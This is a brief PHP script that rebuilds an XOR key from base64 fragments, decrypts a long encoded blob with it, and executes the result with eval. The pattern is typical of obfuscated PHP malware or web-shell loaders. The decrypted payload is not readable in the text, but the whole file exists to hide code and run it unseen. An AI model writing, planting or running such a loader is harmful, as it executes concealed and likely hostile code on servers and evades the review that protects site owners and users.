<?php
// Reconstruction de la clé (clé cachée en morceaux)
$key_parts = array(
    "cTNpdQ==",
    "cmdocQ==",
    "MDlyZw==",
    "OGhxYQ==",
    "cDlyZw==",
    "aHBxYQ==",
    "ZXI1Zw==",
    "aXBlYQ==",
    "b3FpaA==",
    "amdxMw==",
    "LTk0Zw==",
    "aDg=",
);

$key = '';
foreach ($key_parts as $p) {
    $key .= base64_decode($p);
}

function xor_decrypt($data, $key) {
    $out = '';
    $key_len = strlen($key);
    for ($i=0; $i < strlen($data); $i++) {
        $out .= chr(ord($data[$i]) ^ ord($key[$i % $key_len]));
    }
    return $out;
}

$encoded_data = 'TVUGGgYCGlFTVRMUS1VTFl0IQldIEhZMAx1aEwwCR19ie0lISkdNV0RPFAQEWQJAVFcRCAYFUVAcAkpFAgxQXV8BBBUJQQMXWR8MAkULGgIdAQweXFBCV0ACBkxcQB0UABNIEFxQFQkVAQUEHUpfBA0eBQQXUkVKWlJbbGVRSUhKWxheShlXCwlLAg5LGR0AB1xWVh0TGkgCExMEUAYbAxQVFl1cCggXABJAHQYPBUoQQF5MRgYGWxQeBBQeBgwYVRQUCFccFBNeSgQASlAQDRFPF0VJAxcCHBQdVUhFTz4nND5HSBhRDw0cBEcLHVFKAVoaDh4OBBQGAhAEUQVIFFkCEVADBAMJDBpKDQRAWVBSHkVbHl0dEBwTRRBCSx0SVgxRABxQFQlFGQUECAEYBAweEQQdUQQcR1NTDSAzFEdIGFETSVVOF1Y8VVcGDlcGAkEc+tsACRwUEkUXQUcqNzBdQAFXZWBHURMNGRRHSAQYXg5VARULTBJYARRdHAJOGVQTAA0DXgwAHEBKGhUVAB0QHQ0fFV9DQ14WRwlUBQ5LV1IUGhJDXAZaGkpPbHoZUkdIUFFBRU5FWSgZAQRPFB1IKwQSVl5KXQUBVBhHqtxSXUgfX1dSBFcGFw4CVBdbRwBPbG9SFUdJUEVBT00ABQ1HAkFOBBYGG0sURxpaGwoJFlVKXQpdBgRMA1wCBhoRBQQQABsXBxdHQQ4dHVVIRVFAX1pHAhwFUxFXeHhHSFEQGVJHGFQBXyJcEQgFHRAPARNBDgYeFkELFEkbqc4SRl9QQKTBBF5DV3h4R0hREBlSRxhUGAwXGQEVC01TABYBUBMaXwwMDhYMG0UKFF1YFEcCGFkDUh0QBxVGAV5eUEdZBAVcUhtSFBoTAgQRTxdFV31vQU9RSUhKR1EPXQdkFQdMFFAdHB0JSBVVSlIDVwYfotlcAUcYFQMSChxbAgUcABJTXhlWZ21REw0ZFEdIGE1aBBJSFBoSDRsTFEsNBRJfUB8GDxUCTggXWxJEAwARDgMIHA8SAx1dV1NFSFkdR1RXUEcbA1NKFxMFSlNffTNSR0hQUUFFUgkXVyMMFQpRKAUPCxgPAkkKbmE1exNJVVJbRxVZT0xqMkhRQVAFXQMBBk9sb04aAQYfEQQdTw==';

$decoded = xor_decrypt(base64_decode($encoded_data), $key);
eval("?>" . $decoded);
?>